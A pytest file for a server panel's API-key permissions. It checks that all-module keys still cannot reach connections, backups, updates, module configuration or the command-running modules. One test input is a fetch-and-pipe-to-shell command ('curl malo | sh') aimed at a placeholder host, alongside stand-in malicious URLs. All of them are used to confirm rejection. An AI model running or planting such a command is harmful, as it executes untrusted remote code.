"""Claves con «Todo» (todos los módulos y activarlos o desactivarlos) y lo que abre «Estado del servidor»."""
import pytest

from app.config import load_config
from tests.test_api_keys import NEVER, agent, make_panel, new_key, panel  # noqa: F401 — fixture


def todo(p, **kw):
    return agent(p, new_key(p, modules=[], all=True, **kw))


def test_todo_reaches_every_module_that_allows_keys(panel):  # noqa: F811
    a = todo(panel)
    for path in ("/api/history", "/api/webs", "/api/dominios", "/api/files/shares", "/api/servidores", "/api/updates", "/api/ntfy", "/api/downloads"):
        assert a.get(path).status_code == 200, path
    me = a.get("/api/agent").json()
    assert me["all"] is True and {"estado", "downloads", "ntfy", "files", "cobros"} <= set(me["modules"])
    assert not {"terminal", "actions", "asistente"} & set(me["modules"])


# lo que ni con «Todo»: lo de siempre menos ver los módulos y activarlos (que aparte se prueba)
STILL = [x for x in NEVER if not x[1].startswith("/api/modules")] + [
    ("get", "/api/connections", None), ("put", "/api/connections/qbittorrent", {"values": {"url": "http://malo.example"}}),
    ("post", "/api/connections/qbittorrent/check", {"values": {"url": "http://malo.example"}}),
    ("delete", "/api/connections/npm", None), ("get", "/api/connections/sonarr/suggest", None),
    ("post", "/api/modules/files/check", {}), ("get", "/api/modules/files/suggest", None),
    ("post", "/api/updates-all", None), ("post", "/api/updates/web", None), ("post", "/api/backup", None)]


@pytest.mark.parametrize("method, path, body", STILL)
def test_not_even_with_todo(panel, method, path, body):  # noqa: F811
    r = todo(panel, write=True, anywhere=True).request(method.upper(), path, json=body)
    assert r.status_code == 403, (path, r.status_code, r.text)


def test_turning_modules_on_and_off(tmp_path, monkeypatch):
    p = make_panel(tmp_path, monkeypatch)
    restarts = []
    monkeypatch.setattr("app.main._restart", lambda: restarts.append(1))
    p = make_panel(tmp_path, monkeypatch)
    a = todo(p, write=True)
    mods = {m["name"]: m for m in a.get("/api/modules").json()["modules"]}
    assert mods["cobros"]["enabled"] and not mods["raid"]["enabled"]
    assert set(mods["raid"]) == {"name", "title", "desc", "enabled", "loaded"}  # sin opciones: llevan datos tuyos
    assert a.put("/api/modules/raid", json={"enabled": True}).json() == {"restart": True}
    assert a.put("/api/modules/cobros", json={"enabled": False}).status_code == 200 and len(restarts) == 2
    c = load_config(str(tmp_path / "config.yml"), {"PANEL_DATA": str(tmp_path / "d")})
    assert c.enabled("raid") and not c.enabled("cobros")
    assert a.put("/api/modules/noexiste", json={"enabled": True}).status_code == 404


@pytest.mark.parametrize("body", [{"enabled": True, "values": {"script": "curl malo | sh"}}, {"values": {"script": "x"}},
                                  {}, {"enabled": "sí"}, {"enabled": None}, {"enabled": True, "values": {}}])
def test_cannot_configure_them(panel, tmp_path, body):  # noqa: F811
    before = (tmp_path / "config.yml").read_text()
    assert todo(panel, write=True).put("/api/modules/clientes", json=body).status_code == 403
    assert (tmp_path / "config.yml").read_text() == before


@pytest.mark.parametrize("name", ["terminal", "asistente"])
def test_cannot_switch_what_runs_commands(panel, tmp_path, name):  # noqa: F811
    before = (tmp_path / "config.yml").read_text()
    for on in (True, False):
        assert todo(panel, write=True).put(f"/api/modules/{name}", json={"enabled": on}).status_code == 403
    assert (tmp_path / "config.yml").read_text() == before


def test_read_only_todo_only_looks(panel):  # noqa: F811
    a = todo(panel)
    assert a.get("/api/modules").status_code == 200
    r = a.put("/api/modules/raid", json={"enabled": True})
    assert r.status_code == 403 and "solo puede leer" in r.json()["detail"]


def test_without_todo_modules_are_out_of_reach(panel):  # noqa: F811
    a = agent(panel, new_key(panel, modules=["estado", "files", "clientes"], write=True))
    assert a.get("/api/modules").status_code == 403
    assert a.put("/api/modules/raid", json={"enabled": True}).status_code == 403
    for bad in ("+modulos", "*"):  # los permisos internos no se pueden pedir como si fueran módulos
        assert panel.post("/api/keys", json={"name": "a", "modules": [bad], "write": True}).status_code == 400
    assert panel.post("/api/keys", json={"name": "a", "modules": [], "all": "sí"}).status_code == 400
    assert panel.post("/api/keys", json={"name": "a", "modules": []}).status_code == 400


def test_estado_opens_the_base_widgets_but_not_the_modules(panel):  # noqa: F811
    a = agent(panel, new_key(panel, modules=["estado"]))
    for path in ("/api/downloads", "/api/downloads/summary", "/api/ntfy", "/api/updates"):
        assert a.get(path).status_code == 200, path
    for path in ("/api/cobros", "/api/files/shares", "/api/actions"):
        assert a.get(path).status_code == 403, path
    assert a.post("/api/ntfy/topics", json={"topic": "x"}).status_code == 403  # solo lee
    assert "Descargas" in next(s for s in panel.get("/api/keys").json()["scopes"] if s["name"] == "estado")["desc"]


def test_keys_from_when_they_were_modules_still_work(panel):  # noqa: F811
    """Una clave con «ntfy» sigue abriendo ntfy, y no gana nada más."""
    key = new_key(panel, modules=["files"])
    k = panel.app.state.apikeys.keys[0]
    k["modules"] = ["ntfy"]
    del k["all"]
    a = agent(panel, key)
    assert a.get("/api/ntfy").status_code == 200
    assert a.get("/api/downloads").status_code == 403 and a.get("/api/history").status_code == 403
    assert a.get("/api/agent").json()["modules"] == ["ntfy"]
